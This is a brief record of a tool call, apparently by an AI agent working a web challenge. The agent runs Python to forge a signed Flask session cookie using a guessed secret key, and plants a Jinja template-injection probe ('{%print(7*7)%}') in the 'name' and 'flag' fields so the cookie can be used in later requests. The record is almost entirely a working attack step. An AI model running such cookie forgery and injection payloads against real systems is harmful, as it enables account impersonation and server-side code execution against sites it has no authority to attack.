# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s; 输出伪造session cookie字符串用于后续HTTP请求","directly_call_identifier":"forge_session_cookie_fixed","directly_call_tool_name":"bash","directly_call_tool_params":{"command":"python3 -c \"\nimport flask\napp = flask.Flask(__name__)\napp.secret_key = 'your_secret_key'\nwith app.test_request_context():\n    from flask.sessions import SecureCookieSessionInterface\n    si = SecureCookieSessionInterface()\n    s = si.get_signing_serializer(app)\n    session_data = {'user_id': 1, 'name': '{%print(7*7)%}', 'flag': '{%print(7*7)%}'}\n    cookie_value = s.dumps(session_data)\n    print(cookie_value)\n\"","timeout":15}}
```

